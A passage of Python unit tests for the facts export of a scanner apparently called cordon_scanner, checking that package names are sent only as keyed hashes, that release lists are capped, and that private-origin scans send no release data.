    def test_the_name_is_in_no_record_only_its_hash(self, tmp_path: Path) -> None:
        raw = json.dumps(self.record(tmp_path, self.dependency("zq-distinct-name")))
        assert "zq-distinct-name" not in raw

    def test_a_scan_with_more_releases_than_a_record_holds_cuts_them(self, tmp_path: Path) -> None:
        from cordon_scanner.cloud.agent.facts_export import MAX_RELEASES

        record = self.record(
            tmp_path, *[self.dependency(f"p{n}") for n in range(MAX_RELEASES + 30)]
        )
        assert len(record["release_hashes"]) == MAX_RELEASES

    def test_with_no_key_there_is_no_release_hash(self, tmp_path: Path) -> None:
        store = LocalStore(tmp_path / "store")
        assert FactsExport.queue(
            "silver", store, self.result(tmp_path, self.dependency("a")), consent=True
        )
        (record,) = Scan.pending(store)
        assert "release_hashes" not in record

    @pytest.mark.parametrize("mode", ["counts", "silver"])
    def test_a_private_origin_scan_sends_no_release_hash(self, tmp_path: Path, mode: str) -> None:
        internal = TestAScanThatIsNotPublicOriginSendsNoHostOrName
        result = dataclasses.replace(
            internal.scanned(tmp_path / "internal", internal.INTERNAL),
            dependencies=(self.dependency("secret-lib"),),
        )
        store = LocalStore(tmp_path / "store")
        assert FactsExport.queue(
            mode, store, result, consent=True, epoch=self.EPOCH, host_key=self.KEY
        )
        (record,) = Scan.pending(store)
        assert "release_hashes" not in record and "secret-lib" not in json.dumps(record)

    def test_the_name_and_ecosystem_are_the_same_in_any_case_and_with_stray_spaces(self) -> None:
        one = FactsExport.release_hash(self.KEY, "npm", "Left-Pad", "1.0.0")
        assert one == FactsExport.release_hash(self.KEY, " NPM ", "left-pad ", "1.0.0")

    def test_npm_names_keep_their_separators(self) -> None:
        assert FactsExport.release_hash(
            self.KEY, "npm", "foo_bar", "1.0"
        ) != FactsExport.release_hash(self.KEY, "npm", "foo-bar", "1.0")

    def test_a_release_and_a_host_never_share_a_hash_because_no_host_holds_the_release_text(
        self,
    ) -> None:
        """The release text starts with `release:` and holds colons, which a host a scan reached never does: the host is what
        a URL's authority names after any user information."""
        host = FactsExport.url_host("https://release:npm:a@1.0.0/x")
        assert host is not None and ":" not in host and not host.startswith("release")

    def test_another_version_or_another_key_is_another_hash(self) -> None:
        base = FactsExport.release_hash(self.KEY, "npm", "a", "1.0.0")
        assert base != FactsExport.release_hash(self.KEY, "npm", "a", "1.0.1")
        assert base != FactsExport.release_hash("cd" * 32, "npm", "a", "1.0.0")
